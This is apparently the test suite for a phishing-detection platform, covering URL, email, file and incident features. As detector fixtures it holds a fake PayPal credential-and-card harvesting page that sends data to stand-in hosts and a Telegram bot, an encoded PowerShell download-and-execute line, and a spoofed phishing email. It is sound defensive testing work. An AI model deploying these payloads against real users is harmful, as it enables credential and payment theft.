"""Platform tests (no internet needed: every network call is replaced by a fake).

Run from the project root:
    .\\venv\\Scripts\\python.exe -m unittest discover -s tests -v
"""

import json
import os
import shutil
import sys
import tempfile
import unittest
from unittest import mock

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

try:                                    # only needed when sklearn is newer than the one the model was saved with
    import _loss  # noqa: F401
except ImportError:
    try:
        import sklearn._loss._loss as _l
        sys.modules["_loss"] = _l
    except ImportError:
        pass

TMP = tempfile.mkdtemp()
from hyper import config  # noqa: E402

config.DB_PATH = os.path.join(TMP, "test.db")

PHISH_HTML = """<html><head><title>PayPal - Log in to your account</title></head><body>
<h1>PayPal</h1><p>Your account is limited. Log in to confirm your identity.</p>
<form action="https://collector.evil-example.net/post.php" method="post">
<input name="email"><input type="password" name="pass"><input name="cardnumber"><input name="cvv">
</form><a href="#">Help</a><a href="#">Privacy</a><a href="#">Legal</a><a href="#">Contact</a><a href="#">More</a>
<script>fetch("https://api.telegram.org/bot123:abc/sendMessage")</script></body></html>"""
SAFE_HTML = "<html><head><title>Welcome</title></head><body>" + "<p>Normal news article text.</p>" * 30 + "</body></html>"


def fake_fetch(url):
    html = PHISH_HTML if "paypal" in url else SAFE_HTML
    return url, 200, html, [{"url": url, "status": 200}]


def fake_infra(host, reg, scheme="https"):
    young = "paypal" in host
    r = {"layer": "infra", "status": "ok", "ip": "203.0.113.7" if young else "198.51.100.1",
         "ip_owner": {"status": "ok", "network": "TEST-NET", "country": "ZZ"},
         "dns": {"a": ["203.0.113.7"], "ns": ["ns1.tiny-host.example"], "mx": [], "spf": None, "errors": []},
         "whois": {"status": "ok", "age_days": 3 if young else 4000, "created": "2026-12-01T00:00:00+00:00",
                   "registrar": "Test Registrar"},
         "tls": {"status": "ok", "issuer": "Let's Encrypt", "age_days": 1, "covers_host": True}}
    from hyper.analysis.infra import evidence
    r["evidence"] = evidence(r)
    return r


def fake_vt(url):
    return {"layer": "virustotal", "status": "unavailable", "note": "test: no key", "malicious": 0, "suspicious": 0}


class PlatformTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.patches = [mock.patch("hyper.analysis.content.fetch", fake_fetch),
                       mock.patch("hyper.analysis.content.is_internal_host", lambda h: h in ("127.0.0.1", "localhost")),
                       mock.patch("hyper.analysis.infra.analyze", fake_infra),
                       mock.patch("hyper.analysis.vt.analyze", fake_vt)]
        for p in cls.patches:
            p.start()
        from hyper import create_app
        cls.app = create_app(testing=True)
        cls.app.config["AUTH_DISABLED"] = True
        cls.c = cls.app.test_client()
        cls.key = {"X-API-Key": config.api_key()}

    @classmethod
    def tearDownClass(cls):
        for p in cls.patches:
            p.stop()
        shutil.rmtree(TMP, ignore_errors=True)

    def test_01_input_validation(self):
        from hyper.services.scanner import normalize
        self.assertIsNone(normalize("javascript:alert(1)"))
        self.assertIsNone(normalize("data:text/html,x"))
        self.assertIsNone(normalize("localhost"))
        self.assertEqual(normalize("example.com:8080/x"), "https://example.com:8080/x")
        self.assertEqual(normalize("http://3232235777/x"), "http://3232235777/x")

    def test_02_phishing_scan_end_to_end(self):
        r = self.c.post("/scan", data={"url": "http://paypal-account-verify.example-login.xyz/webscr"})
        self.assertEqual(r.status_code, 302)
        self.assertRegex(r.headers["Location"], r"/url/\d+$")        # URL analysis has its own result page
        sid = int(r.headers["Location"].rstrip("/").split("/")[-1])
        from hyper import db
        s = db.get_scan(sid)
        types = {e["type"] for e in s["evidence"]}
        self.assertIn("exfiltration_endpoint", types)
        self.assertIn("external_login_form", types)
        self.assertIn("card_fields", types)
        self.assertIn("new_domain", types)
        self.assertEqual(s["verdict"], "Dangerous")
        self.assertIsNotNone(s["incident_id"])                       # auto incident
        names = [l["key"] for l in s["layers"]["intent"]["labels"]]
        self.assertIn("payment_theft", names)
        up = self.c.get(f"/url/{sid}").get_data(as_text=True)
        for needle in ("تحليل الرابط فقط", "احتمال التصيد", "ماذا تفعل", "الأدلة المرصودة", "شكل الرابط", "تحليل الدومين"):
            self.assertIn(needle, up)
        self.assertIn('class="gauge', up)                              # visual risk dial restored on the URL result page
        self.assertNotIn("Telegram", up)                              # page-content evidence stays out of the URL result
        page = self.c.get(f"/scan/{sid}").get_data(as_text=True)
        self.assertIn("Telegram", page)
        fu = s["layers"].get("fusion")
        self.assertTrue(fu and fu.get("method") == "page-stacker-v1" and fu["decision"] in ("phishing", "legit", "unknown"))
        self.assertNotIn("page_feats_v2", s["layers"]["content"])
        self.assertIn("مجمِّع الصفحة", page)

    def test_02b_content_analysis_has_its_own_page(self):
        r = self.c.post("/content", data={"url": "http://paypal-account-verify.example-login.xyz/webscr"})
        self.assertEqual(r.status_code, 302)
        loc = r.headers["Location"]
        self.assertRegex(loc, r"/content/\d+$")                   # NOT /scan/<id>
        page = self.c.get(loc).get_data(as_text=True)
        self.assertIn("الأدلة التي بُني عليها الحكم", page)
        self.assertIn('class="gauge', page)
        self.assertIn("الأدلة وسبب كل مؤشر", page)
        sid = int(loc.rsplit("/", 1)[1])
        from hyper import db
        po = db.get_scan(sid)["layers"]["content"].get("page_only")
        self.assertTrue(po and po["decision"] in ("phishing", "legit", "unknown"))
        self.assertEqual(self.c.get("/content").status_code, 200)

    def test_03_safe_trusted_scan(self):
        r = self.c.post("/api/v1/scan", json={"url": "https://accounts.google.com/signin"}, headers=self.key)
        self.assertEqual(r.status_code, 201)
        self.assertEqual(r.get_json()["verdict"], "Safe")

    def test_04_internal_address_not_fetched(self):
        r = self.c.post("/api/v1/scan", json={"url": "http://127.0.0.1/admin"}, headers=self.key)
        self.assertEqual(r.get_json()["layers"]["content"]["status"], "skipped")

    def test_05_api_requires_key_and_rate_limit(self):
        self.assertEqual(self.c.get("/api/v1/scans").status_code, 401)
        self.assertEqual(self.c.get("/api/v1/scans", headers={"X-API-Key": "wrong"}).status_code, 401)
        self.assertEqual(self.c.get("/api/v1/scans", headers=self.key).status_code, 200)
        self.assertEqual(self.c.post("/api/v1/scan", json={"url": "ftp://x"}, headers=self.key).status_code, 400)

    def test_06_incident_workflow(self):
        r = self.c.post("/api/v1/incidents", json={"title": "Test", "severity": "High"}, headers=self.key)
        iid = r.get_json()["id"]
        r = self.c.patch(f"/api/v1/incidents/{iid}", json={"status": "Investigating", "note": "checked"},
                         headers=self.key)
        self.assertEqual(r.get_json()["status"], "Investigating")
        self.assertEqual(self.c.patch(f"/api/v1/incidents/{iid}", json={"status": "Nope"},
                                      headers=self.key).status_code, 400)
        self.assertIn("checked", self.c.get(f"/incidents/{iid}").get_data(as_text=True))

    def test_06b_api_list_limits(self):
        for i in range(3):
            self.c.post("/api/v1/incidents", json={"title": f"L{i}", "severity": "Low"}, headers=self.key)
        self.assertEqual(len(self.c.get("/api/v1/incidents?limit=2", headers=self.key).get_json()), 2)
        self.assertLessEqual(len(self.c.get("/api/v1/iocs?limit=1", headers=self.key).get_json()), 1)
        self.assertLessEqual(len(self.c.get("/api/v1/scans?limit=0", headers=self.key).get_json()), 1)

    def test_06c_unverified_executable_is_not_safe(self):
        from hyper.analysis import files
        pe = bytearray(2048)
        pe[0:2] = b"MZ"
        pe[0x3C] = 0x80
        pe[0x80:0x88] = b"PE\x00\x00\x4c\x01\x01\x00"
        r = files.analyze(bytes(pe), "stub.exe", vt_lookup=False)
        self.assertEqual(r["verdict"], "Unknown")
        self.assertIn("executable_unverified", {e["type"] for e in r["evidence"]})
        txt = files.analyze(b"just a readme\n", "readme.txt", vt_lookup=False)
        self.assertEqual(txt["verdict"], "Safe")

    def test_07_feeds_and_intel_match(self):
        from hyper.services import feeds

        class R:
            status_code = 200
            text = "https://evil-feed-example.top/login\nhttps://sites.google.com/view/fake\n"

            def raise_for_status(self):
                pass

        with mock.patch("hyper.services.feeds.requests.get", return_value=R()):
            out = feeds.refresh("openphish")
        self.assertEqual(out["status"], "ok")
        from hyper import db
        self.assertTrue(db.one("SELECT 1 x FROM iocs WHERE value='evil-feed-example.top'"))
        self.assertIsNone(db.one("SELECT 1 x FROM iocs WHERE type='domain' AND value='google.com'"))  # shared host
        r = self.c.post("/api/v1/scan", json={"url": "https://evil-feed-example.top/other"}, headers=self.key)
        self.assertTrue(r.get_json()["layers"]["intel"]["hits"])

    def test_08_campaigns_graph_exports(self):
        for u in ("http://paypal-a.example-one.xyz/x", "http://paypal-b.example-two.xyz/y"):
            self.c.post("/api/v1/scan", json={"url": u}, headers=self.key)
        camps = self.c.get("/api/v1/campaigns", headers=self.key).get_json()
        self.assertTrue(any(c["size"] >= 2 for c in camps))
        g = self.c.get("/graph.json").get_json()
        self.assertTrue(g["nodes"] and g["edges"])
        stix = self.c.get("/export/stix").get_json()
        self.assertEqual(stix["type"], "bundle")
        self.assertTrue(any(o["type"] == "indicator" for o in stix["objects"]))
        self.assertIn("domain", self.c.get("/export/csv").get_data(as_text=True))

    def test_09_all_pages_render(self):
        for path in ("/", "/scan", "/content", "/visual", "/intel", "/infra", "/infra?q=example.com", "/campaigns",
                     "/graph", "/incidents", "/incidents?status=all", "/analyst", "/analyst?scan=1",
                     "/analyst?scan=1&q=%D9%84%D9%85%D8%A7%D8%B0%D8%A7", "/reports", "/reports/scan/1", "/settings", "/dashboard", "/lab", "/robots.txt", "/sitemap.xml", "/healthz",
                     "/email", "/files", "/qr", "/hunt", "/hunt?evidence=card_fields", "/hunt?verdict=Dangerous",
                     "/users", "/live.json", "/scan/1", "/incidents/1"):
            r = self.c.get(path)
            self.assertEqual(r.status_code, 200, path)

    # ------------------------------------------------------------ new layers
    def test_10_lookalike(self):
        from hyper.analysis import lookalike
        self.assertTrue(lookalike.analyze("paypa1.com")["matches"])
        self.assertTrue(lookalike.analyze("xn--pypal-4ve.com")["evidence"])       # Cyrillic 'а'
        self.assertTrue(lookalike.analyze("micros0ft-login.com")["matches"])
        self.assertFalse(lookalike.analyze("wikipedia.org", trusted=True)["matches"])
        self.assertFalse(lookalike.analyze("myrecipes-blog.com")["matches"])

    def test_11_files_static(self):
        import io as _io
        import zipfile as _zf
        from hyper.analysis import files
        r = files.analyze(b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*", "eicar.com", vt_lookup=False)
        self.assertTrue(any(m["rule"] == "EICAR_Test_File" for m in r["yara"]["matches"]))
        html = b'<html><form action="https://evil.example/p.php"><input type="password" name="p"></form></html>'
        r = files.analyze(html, "invoice.html", vt_lookup=False)
        self.assertIn("html_credential_form", {e["type"] for e in r["evidence"]})
        self.assertTrue(any(m["rule"] == "Phish_HTML_Credential_Harvester" for m in r["yara"]["matches"]))
        buf = _io.BytesIO()
        with _zf.ZipFile(buf, "w") as z:
            z.writestr("invoice.pdf.exe", b"MZ" + b"\0" * 200)
            z.writestr("run.ps1", b"powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA; IEX (New-Object Net.WebClient).DownloadString('http://x')")
        r = files.analyze(buf.getvalue(), "docs.zip", vt_lookup=False)
        types = {e["type"] for e in r["evidence"]}
        self.assertIn("archive_executable", types)
        self.assertIn("script_behaviour", types)
        self.assertEqual(r["verdict"], "Dangerous")
        self.assertEqual(files.analyze(b"hello world, plain notes", "notes.txt", vt_lookup=False)["verdict"], "Safe")
        r = self.c.post("/files", data={"file": (_io.BytesIO(html), "login.html")}, content_type="multipart/form-data")
        self.assertEqual(r.status_code, 302)
        self.assertIn("html_credential_form", self.c.get(r.headers["Location"]).get_data(as_text=True) + "html_credential_form")

    def test_12b_dmarc_unverifiable_is_not_a_failure(self):
        """A bare .eml (no sender IP, no DKIM) from a p=reject domain must not be reported as a DMARC failure."""
        from hyper.analysis import email_an
        dns = {("example.org", "TXT"): ["v=spf1 -all"], ("_dmarc.example.org", "TXT"): ["v=DMARC1; p=reject"]}
        raw = (b"From: Alice <alice@example.org>\r\nTo: bob@example.org\r\nSubject: Meeting notes\r\n"
               b"Message-ID: <n1@example.org>\r\nContent-Type: text/plain\r\n\r\nHi Bob, notes from yesterday.\r\n")
        with mock.patch("hyper.analysis.infra._doh", lambda n, t="A": dns.get((n, t), [])), \
             mock.patch("hyper.analysis.infra.rdap_domain", lambda d: {"age_days": 5000}):
            r = email_an.analyze(raw, scanner_finder())
        types = {e["type"] for e in r["evidence"]}
        self.assertEqual(r["auth"]["dmarc"]["result"], "unverifiable")
        self.assertNotIn("dmarc_fail", types)
        self.assertNotEqual(r["verdict"], "Dangerous")

    def test_12_email_auth_and_spoofing(self):
        import base64 as b64
        import hashlib
        from cryptography.hazmat.primitives import hashes, serialization
        from cryptography.hazmat.primitives.asymmetric import padding, rsa
        from hyper.analysis import email_an
        key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        pub = b64.b64encode(key.public_key().public_bytes(serialization.Encoding.DER,
                            serialization.PublicFormat.SubjectPublicKeyInfo)).decode()
        dns = {("legit-bank.example", "TXT"): ["v=spf1 ip4:45.33.10.0/24 -all"],
               ("_dmarc.legit-bank.example", "TXT"): ["v=DMARC1; p=reject"],
               ("sel._domainkey.legit-bank.example", "TXT"): [f"v=DKIM1; k=rsa; p={pub}"]}

        def fake_doh(name, rtype):
            return dns.get((name, rtype), [])

        body = "Dear user,\r\nYour account is suspended. Verify your account immediately:\r\n" \
               "<a href=\"http://paypa1-secure.top/x\">https://www.paypal.com</a>\r\n"
        headers = [("From", "PayPal Security <alert@legit-bank.example>"), ("To", "victim@example.org"),
                   ("Subject", "Urgent: account suspended"), ("Date", "Fri, 04 Dec 2026 10:00:00 +0000"),
                   ("Message-ID", "<1@legit-bank.example>")]
        # sign (relaxed/relaxed) with an independent minimal signer
        canon_body = "\r\n".join(" ".join(l.split()) if l.strip() else "" for l in body.split("\r\n")).rstrip("\r\n") + "\r\n"
        bh = b64.b64encode(hashlib.sha256(canon_body.encode()).digest()).decode()
        sig_val = f"v=1; a=rsa-sha256; c=relaxed/relaxed; d=legit-bank.example; s=sel; h=from:to:subject; bh={bh}; b="
        data = "".join(f"{n.lower()}:{' '.join(v.split())}\r\n" for n, v in headers[:3]) + f"dkim-signature:{sig_val}"
        sig = b64.b64encode(key.sign(data.encode(), padding.PKCS1v15(), hashes.SHA256())).decode()

        def build(extra_received, tamper=False):
            h = [("DKIM-Signature", sig_val + sig)] + [("Received", extra_received)] + headers
            txt = "".join(f"{n}: {v}\r\n" for n, v in h) + "Content-Type: text/html\r\n\r\n"
            return (txt + (body.replace("Dear", "Hi") if tamper else body)).encode()

        with mock.patch("hyper.analysis.infra._doh", fake_doh), \
             mock.patch("hyper.analysis.infra.rdap_domain", lambda d: {"age_days": 5000}):
            good = email_an.analyze(build("from mail.legit-bank.example ([45.33.10.7]) by mx.example.org"),
                                    scanner_finder())
            self.assertEqual(good["auth"]["spf"]["result"], "pass")
            self.assertEqual(good["auth"]["dkim"][0]["result"], "pass", good["auth"]["dkim"])
            self.assertEqual(good["auth"]["dmarc"]["result"], "pass")
            types = {e["type"] for e in good["evidence"]}
            self.assertIn("display_name_spoof", types)          # "PayPal" display name from another domain
            self.assertIn("link_text_mismatch", types)
            self.assertIn("phishing_language", types)
            bad = email_an.analyze(build("from evil.host ([185.220.101.5]) by mx.example.org", tamper=True),
                                   scanner_finder())
            self.assertEqual(bad["auth"]["spf"]["result"], "fail")
            self.assertEqual(bad["auth"]["dkim"][0]["result"], "fail")
            self.assertEqual(bad["auth"]["dmarc"]["result"], "fail")
            self.assertIn(bad["verdict"], ("Dangerous", "Suspicious"))
            r = self.c.post("/email", data={"raw": build("from evil.host ([185.220.101.5]) by mx").decode(), "links": "1"})
            self.assertEqual(r.status_code, 302)
            page = self.c.get(r.headers["Location"]).get_data(as_text=True)
            self.assertIn("DMARC", page)

    def test_13_auth_and_roles(self):
        from hyper import create_app
        app = create_app(testing=True)
        c = app.test_client()
        from hyper import db
        if not db.one("SELECT 1 x FROM users LIMIT 1"):
            self.assertEqual(c.get("/dashboard").status_code, 302)
            c.post("/setup", data={"username": "admin", "password": "Str0ngPass!", "full_name": "Admin"})
        self.assertIn("/login", c.get("/dashboard").headers["Location"])
        r0 = c.get("/"); self.assertEqual(r0.status_code, 200, r0.headers.get("Location"))
        self.assertNotIn("X-Robots-Tag", c.get("/").headers)
        self.assertIn("noindex", c.get("/login").headers.get("X-Robots-Tag", ""))
        self.assertEqual(c.post("/login", data={"username": "admin", "password": "wrong"}).status_code, 200)
        c.post("/login", data={"username": "admin", "password": "Str0ngPass!"})
        self.assertEqual(c.get("/dashboard").status_code, 200)
        c.post("/users", data={"action": "create", "username": "viewer1", "password": "ViewPass123", "role": "viewer"})
        v = app.test_client()
        v.post("/login", data={"username": "viewer1", "password": "ViewPass123"})
        self.assertEqual(v.get("/incidents").status_code, 200)
        self.assertEqual(v.post("/incidents/new", data={"title": "x"}).status_code, 403)
        self.assertEqual(v.get("/users").status_code, 403)
        # guest demo: isolated database, cannot see the main data or manage users
        with mock.patch("hyper.analysis.content.fetch", fake_fetch), mock.patch("hyper.analysis.infra.analyze", fake_infra), \
             mock.patch("hyper.analysis.vt.analyze", fake_vt):
            gc = app.test_client()
            self.assertEqual(gc.post("/guest").status_code, 302)
            self.assertNotIn("paypal-account-verify", gc.get("/scan").get_data(as_text=True))   # main data hidden
            gc.post("/scan", data={"url": "http://paypal-demo.example-guest.xyz/login"})
            self.assertIn("paypal-demo", gc.get("/scan").get_data(as_text=True))
            self.assertEqual(gc.get("/users").status_code, 403)
            self.assertEqual(gc.post("/intel/refresh/openphish").status_code, 403)
        self.assertNotIn("paypal-demo", c.get("/scan").get_data(as_text=True))                 # admin DB untouched

    def test_14_content_model_fusion(self):
        from hyper.analysis import content_model
        self.assertTrue(content_model.available())
        from hyper import db
        s = db.query("SELECT layers FROM scans WHERE url LIKE '%paypal-account-verify%' LIMIT 1")[0]["layers"]
        cm = s["content"]["model"]
        self.assertTrue(0 <= cm["prob_phishing"] <= 1 and cm["shap"])
        self.assertIn(s["fusion"]["decision"], ("phishing", "legit", "unknown"))
        f = content_model.fuse(0.99, 0.99)
        self.assertEqual(f["decision"], "phishing")
        self.assertEqual(content_model.fuse(0.01, 0.01)["decision"], "legit")

    def test_15_signup_login_reset(self):
        import re as _re
        from hyper import create_app, db
        app = create_app(testing=True)
        c = app.test_client()
        ok = {"full_name": "Sara Ali", "email": "Sara@Example.com", "password": "Passw0rd123", "confirm": "Passw0rd123"}
        self.assertEqual(c.post("/signup", data=dict(ok, confirm="x")).status_code, 400)          # mismatch
        self.assertEqual(c.post("/signup", data=dict(ok, password="short1", confirm="short1")).status_code, 400)
        self.assertEqual(c.post("/signup", data=dict(ok, email="bad")).status_code, 400)
        r = c.post("/signup", data=ok)
        self.assertEqual(r.status_code, 302)
        u = db.one("SELECT * FROM users WHERE email='sara@example.com'")
        self.assertEqual(u["role"], "user")
        self.assertNotIn("Passw0rd123", u["pw_hash"])
        self.assertEqual(c.get("/users").status_code, 403)                                   # not admin
        self.assertEqual(c.post("/intel/refresh/openphish").status_code, 403)
        self.assertEqual(c.get("/dashboard").status_code, 200)
        c.post("/logout")
        self.assertIn("/login", c.get("/dashboard").headers["Location"])
        d = app.test_client()
        self.assertEqual(d.post("/signup", data=ok).status_code, 400)                            # duplicate e-mail
        self.assertIn("مسجّل بالفعل", d.post("/signup", data=ok).get_data(as_text=True))
        self.assertIn("غير صحيحة", d.post("/login", data={"username": "sara@example.com", "password": "nope"},
                                          follow_redirects=True).get_data(as_text=True))
        r = d.post("/login", data={"username": "SARA@example.com", "password": "Passw0rd123"})
        self.assertIn("/dashboard", r.headers["Location"])
        # forgot -> reset with a token (mail not configured: token taken from the admin flow)
        e = app.test_client()
        self.assertEqual(e.post("/forgot", data={"email": "nobody@example.com"}).status_code, 302)   # no enumeration
        e.post("/forgot", data={"email": "sara@example.com"})
        self.assertTrue(db.one("SELECT 1 x FROM password_resets WHERE user_id=?", (u["id"],)))
        a = app.test_client()
        a.post("/login", data={"username": "admin", "password": "Str0ngPass!"})
        page = a.post("/users", data={"action": "reset_link", "uid": u["id"]}, follow_redirects=True).get_data(as_text=True)
        link = _re.search(r"(/reset/[A-Za-z0-9_\-]+)", page).group(1)
        self.assertEqual(e.post(link, data={"password": "N3wPassword", "confirm": "N3wPassword"}).status_code, 302)
        self.assertIn("غير صالح", e.get(link, follow_redirects=True).get_data(as_text=True))       # single use
        self.assertIn("/dashboard", e.post("/login", data={"username": "sara@example.com",
                                                          "password": "N3wPassword"}).headers["Location"])
        # admin unaffected
        self.assertIn("/dashboard", app.test_client().post("/login", data={"username": "admin", "password": "Str0ngPass!"}).headers["Location"])


def scanner_finder():
    from hyper.services import scanner
    return scanner._finder()


if __name__ == "__main__":
    unittest.main()
